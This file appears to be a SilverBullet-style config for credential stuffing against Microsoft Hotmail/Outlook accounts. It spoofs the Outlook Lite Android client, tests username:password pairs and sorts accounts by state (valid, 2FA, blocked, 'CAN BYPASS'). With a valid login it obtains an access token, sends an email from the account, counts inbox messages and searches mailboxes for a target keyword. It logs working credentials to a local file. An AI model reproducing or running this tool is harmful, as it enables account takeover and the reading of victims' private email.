GenerateGuid $"D" -> VAR "COID" 

HttpRequest xNet GET $"https://odc.officeapps.live.com/odc/emailhrd/getidp?hm=1&emailAddress=<USER>" 
  
  HEADER $"X-OneAuth-AppName: Outlook Lite" 
  HEADER $"X-Office-Version: 3.11.0-minApi24" 
  HEADER $"X-CorrelationId: <COID>" 
  HEADER $"X-Office-Application: 145" 
  HEADER $"X-OneAuth-Version: 1.83.0" 
  HEADER $"X-Office-Platform: Android" 
  HEADER $"X-Office-Platform-Version: 28" 
  HEADER $"Enlightened-Hrd-Client: 0" 
  HEADER $"X-OneAuth-AppId: com.microsoft.outlooklite" 
  HEADER $"User-Agent: Dalvik/2.1.0 (Linux; U; Android 9; SM-G975N Build/PQ3B.190801.08041932)" 
  HEADER $"Host: odc.officeapps.live.com" 
  HEADER $"Connection: Keep-Alive" 
  HEADER $"Accept-Encoding: gzip" 

KeyCheck 
  KEYCHAIN Failure OR 
    KEY $"Neither" 
    KEY $"Both" 
    KEY $"Placeholder" 
    KEY $"OrgId" 
  KEYCHAIN Success OR 
    KEY $"MSAccount" 

HttpRequest xNet GET $"https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?client_info=1&haschrome=1&login_hint=<USER>&mkt=en&response_type=code&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D" 
  
  HEADER $"Host: login.microsoftonline.com" 
  HEADER $"Connection: keep-alive" 
  HEADER $"Upgrade-Insecure-Requests: 1" 
  HEADER $"User-Agent: Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0" 
  HEADER $"Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9" 
  HEADER $"return-client-request-id: false" 
  HEADER $"client-request-id: 205740b4-7709-4500-a45b-b8e12f66c738" 
  HEADER $"x-ms-sso-ignore-sso: 1" 
  HEADER $"correlation-id: <COID>" 
  HEADER $"x-client-ver: 1.1.0+9e54a0d1" 
  HEADER $"x-client-os: 28" 
  HEADER $"x-client-sku: MSAL.xplat.android" 
  HEADER $"x-client-src-sku: MSAL.xplat.android" 
  HEADER $"X-Requested-With: com.microsoft.outlooklite" 
  HEADER $"Sec-Fetch-Site: none" 
  HEADER $"Sec-Fetch-Mode: navigate" 
  HEADER $"Sec-Fetch-User: ?1" 
  HEADER $"Sec-Fetch-Dest: document" 
  HEADER $"Accept-Encoding: gzip, deflate" 
  HEADER $"Accept-Language: en-US,en;q=0.9" 

Parse $"<SOURCE>" LR $"urlPost:'" $"'" -> VAR "URL" 

Parse $"<SOURCE>" LR $"name=\"PPFT\" id=\"i0327\" value=\"" $"\"" -> VAR "PPFT" 

Parse $"<ADDRESS>" LR $"" $"haschrome=1" -> VAR "AD" 

ConstantString $"i13=1&login=<USER>&loginfmt=<USER>&type=11&LoginOptions=1&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd=<PASS>&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid=&PPFT=<PPFT>&PPSX=PassportR&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0&isSignupPost=0&isRecoveryAttemptPost=0&i19=9960" -> VAR "LEN" 

HttpRequest xNet POST $"<URL>" AutoRedirect=False 
  CONTENT $"i13=1&login=<USER>&loginfmt=<USER>&type=11&LoginOptions=1&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd=<PASS>&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid=&PPFT=<PPFT>&PPSX=PassportR&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0&isSignupPost=0&isRecoveryAttemptPost=0&i19=9960" 
  CONTENTTYPE "application/x-www-form-urlencoded" 
  HEADER $"Host: login.live.com" 
  HEADER $"Connection: keep-alive" 
  HEADER $"Content-Length: <LEN>" 
  HEADER $"Cache-Control: max-age=0" 
  HEADER $"Upgrade-Insecure-Requests: 1" 
  HEADER $"Origin: https://login.live.com" 
  HEADER $"Content-Type: application/x-www-form-urlencoded" 
  HEADER $"User-Agent: Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0" 
  HEADER $"Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9" 
  HEADER $"X-Requested-With: com.microsoft.outlooklite" 
  HEADER $"Sec-Fetch-Site: same-origin" 
  HEADER $"Sec-Fetch-Mode: navigate" 
  HEADER $"Sec-Fetch-User: ?1" 
  HEADER $"Sec-Fetch-Dest: document" 
  HEADER $"Referer: <AD>haschrome=1" 
  HEADER $"Accept-Encoding: gzip, deflate" 
  HEADER $"Accept-Language: en-US,en;q=0.9" 
  HEADER $"Cookie: MSPRequ=<COOKIES(MSPRequ)>; uaid=<COOKIES(uaid)>; RefreshTokenSso=<COOKIES(RefreshTokenSso)>; MSPOK=<COOKIES(MSPOK)>; OParams=<COOKIES(OParams)>; MicrosoftApplicationsTelemetryDeviceId=<COID>" 

CountOccurrences $"<SOURCE>" $"error" -> VAR "ERRORS" 

KeyCheck BanOnToCheck=False 
  KEYCHAIN Success OR 
    KEY "<COOKIES{*}>" Contains $"JSH" 
    KEY "<COOKIES{*}>" Contains $"JSHP" 
    KEY "<COOKIES{*}>" Contains $"ANON" 
    KEY "<COOKIES{*}>" Contains $"WLSSC" 
    KEY "<ADDRESS>" Contains $"https://login.live.com/oauth20_desktop.srf?" 
  KEYCHAIN Failure OR 
    KEY $"account or password is incorrect" 
    KEY "<ERRORS>" GreaterThan $"0" 
  KEYCHAIN Custom "CAN BYPASS" OR 
    KEY $"https://account.live.com/identity/confirm" 
    KEY $"action=\"https://account.live.com/Consent/Update" 
  KEYCHAIN Custom "2FACTOR" OR 
    KEY $"https://account.live.com/recover" 
  KEYCHAIN Custom "BLOCKED" OR 
    KEY $"https://account.live.com/Abuse" 
    KEY "<ADDRESS>" Contains $"https://login.live.com/finisherror.srf" 
  KEYCHAIN Ban OR 
    KEY $"too many times with" 

KeyCheck BanOnToCheck=False 
  KEYCHAIN Failure OR 
    KEY "<ERRORS>" GreaterThan $"0" 

Parse $"<HEADERS(Location)>" LR $"code=" $"&" -> VAR "Code" 

Parse $"<COOKIES(MSPCID)>" LR $"" $"" -> VAR "MSPCID" 

ToUpperCase $"<MSPCID>" -> VAR "CID" 

HttpRequest xNet POST $"https://login.microsoftonline.com/consumers/oauth2/v2.0/token" AutoRedirect=False 
  CONTENT $"client_info=1&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D&grant_type=authorization_code&code=<Code>&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access" 
  CONTENTTYPE "application/x-www-form-urlencoded" 

KeyCheck 
  KEYCHAIN Success OR 
    KEY $"access_token" 

Parse $"<SOURCE>" JSON $"access_token" -> VAR "ATK" 

HttpRequest xNet GET $"https://substrate.office.com/profileb2/v2.0/me/V1Profile" 
  
  HEADER $"User-Agent: Outlook-Android/2.0" 
  HEADER $"Pragma: no-cache" 
  HEADER $"Accept: application/json" 
  HEADER $"ForceSync: false" 
  HEADER $"Authorization: Bearer <ATK>" 
  HEADER $"X-AnchorMailbox: CID:<CID>" 
  HEADER $"Host: substrate.office.com" 
  HEADER $"Connection: Keep-Alive" 
  HEADER $"Accept-Encoding: gzip" 

Parse $"<SOURCE>" JSON $"location" CreateEmpty=False -> CAP "Country" 
  SAFE 


HttpRequest xNet POST $"https://outlook.live.com/owa/service.svc?action=SendItem&app=Mail"
  CONTENT $"{
    \"__type\": \"SendItemJsonRequest:#Exchange\",
    \"Header\": {
      \"RequestServerVersion\": \"Exchange2015\"
    },
    \"Body\": {
      \"ItemIds\": [],
      \"SaveItemToFolder\": true,
      \"ReferenceItemId\": null,
      \"MessageDisposition\": \"SendAndSaveCopy\",
      \"Items\": [
        {
          \"__type\": \"Message:#Exchange\",
          \"Subject\": \"SilverBullet Test\",
          \"Body\": {
            \"BodyType\": \"Text\",
            \"Value\": \"hello\"
          },
          \"ToRecipients\": [
            {
              \"EmailAddress\": {
                \"Address\": \"<USER>\"
              }
            }
          ]
        }
      ]
    }
  }"
  CONTENTTYPE "application/json"
  HEADER $"authorization: Bearer <ATK>"
  HEADER $"x-owa-sessionid: <COID>"
  HEADER $"x-owa-correlationid: <COID>"
  HEADER $"User-Agent: Mozilla/5.0"
  
HttpRequest xNet POST $"https://outlook.live.com/owa/<USER>/startupdata.ashx?app=Mini&n=0" 
  CONTENT $"" 
  CONTENTTYPE "application/json" 
  HEADER $"Host: outlook.live.com" 
  HEADER $"content-length: 0" 
  HEADER $"x-owa-sessionid: <COID>" 
  HEADER $"x-req-source: Mini" 
  HEADER $"authorization: Bearer <ATK>" 
  HEADER $"user-agent: Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36" 
  HEADER $"action: StartupData" 
  HEADER $"x-owa-correlationid: <COID>" 
  HEADER $"ms-cv: YizxQK73vePSyVZZXVeNr+.3" 
  HEADER $"content-type: application/json; charset=utf-8" 
  HEADER $"accept: */*" 
  HEADER $"origin: https://outlook.live.com" 
  HEADER $"x-requested-with: com.microsoft.outlooklite" 
  HEADER $"sec-fetch-site: same-origin" 
  HEADER $"sec-fetch-mode: cors" 
  HEADER $"sec-fetch-dest: empty" 
  HEADER $"referer: https://outlook.live.com/" 
  HEADER $"accept-encoding: gzip, deflate" 
  HEADER $"accept-language: en-US,en;q=0.9" 

Parse $"<SOURCE>" LR $"DisplayName\":\"Inbox\",\"TotalCount\":" $",\"" CreateEmpty=False -> CAP "Total Inbox Message" 
  SAFE 

!Parse $"<SOURCE>" LR $"\"UnreadCount\":" $"," -> CAP "Total Unread Message" 
!  SAFE 

!Parse $"<SOURCE>" LR $"\"ConversationTopic\":\"" $"\"," -> CAP "Inbox Subject" 
!  SAFE 

KeyCheck BanOnToCheck=False 
  KEYCHAIN Custom "FREE" OR 
    KEY "<Total inbox>" LessThan $"1" 

HttpRequest xNet POST $"https://outlook.live.com/search/api/v2/query?n=124&cv=tNZ1DVP5NhDwG%2FDUCelaIu.124" 
  CONTENT $"{\"Cvid\":\"7ef2720e-6e59-ee2b-a217-3a4f427ab0f7\",\"Scenario\":{\"Name\":\"owa.react\"},\"TimeZone\":\"Egypt Standard Time\",\"TextDecorations\":\"Off\",\"EntityRequests\":[{\"EntityType\":\"Conversation\",\"ContentSources\":[\"Exchange\"],\"Filter\":{\"Or\":[{\"Term\":{\"DistinguishedFolderName\":\"msgfolderroot\"}},{\"Term\":{\"DistinguishedFolderName\":\"DeletedItems\"}}]},\"From\":0,\"Query\":{\"QueryString\":\"<K>\"},\"RefiningQueries\":null,\"Size\":25,\"Sort\":[{\"Field\":\"Score\",\"SortDirection\":\"Desc\",\"Count\":3},{\"Field\":\"Time\",\"SortDirection\":\"Desc\"}],\"EnableTopResults\":true,\"TopResultsCount\":3}],\"AnswerEntityRequests\":[{\"Query\":{\"QueryString\":\"<K>\"},\"EntityTypes\":[\"Event\",\"File\"],\"From\":0,\"Size\":10,\"EnableAsyncResolution\":true}],\"QueryAlterationOptions\":{\"EnableSuggestion\":true,\"EnableAlteration\":true,\"SupportedRecourseDisplayTypes\":[\"Suggestion\",\"NoResultModification\",\"NoResultFolderRefinerModification\",\"NoRequeryModification\",\"Modification\"]},\"LogicalId\":\"446c567a-02d9-b739-b9ca-616e0d45905c\"}" 
  CONTENTTYPE "application/json" 
  HEADER $"User-Agent: Outlook-Android/2.0" 
  HEADER $"Pragma: no-cache" 
  HEADER $"Accept: application/json" 
  HEADER $"ForceSync: false" 
  HEADER $"Authorization: Bearer <ATK>" 
  HEADER $"X-AnchorMailbox: CID:<CID>" 
  HEADER $"Host: substrate.office.com" 
  HEADER $"Connection: Keep-Alive" 
  HEADER $"Accept-Encoding: gzip" 

Parse $"<SOURCE>" JSON $"ConversationTopic" -> CAP "Inbox Subject" 
  SAFE 

Parse $"<SOURCE>" JSON $"Total" CreateEmpty=False -> VAR "Count" 

#31 KeyCheck BanOnToCheck=False 
  KEYCHAIN Custom "FREE" OR 
    KEY "<Count>" Contains $"0" 
  KEYCHAIN Success OR 
    KEY "<Count>" GreaterThan $"0" 

ConstantString $"[<K>] - <Count>" -> CAP "Total Keyword Inbox" 

#33 FileAppendLines $"Hotmail Inbox Searcher v4.txt" 
  CONTENT $"<USER>:<PASS> - Target Keyword [<K>] - Total Keyword Message <Count> " 
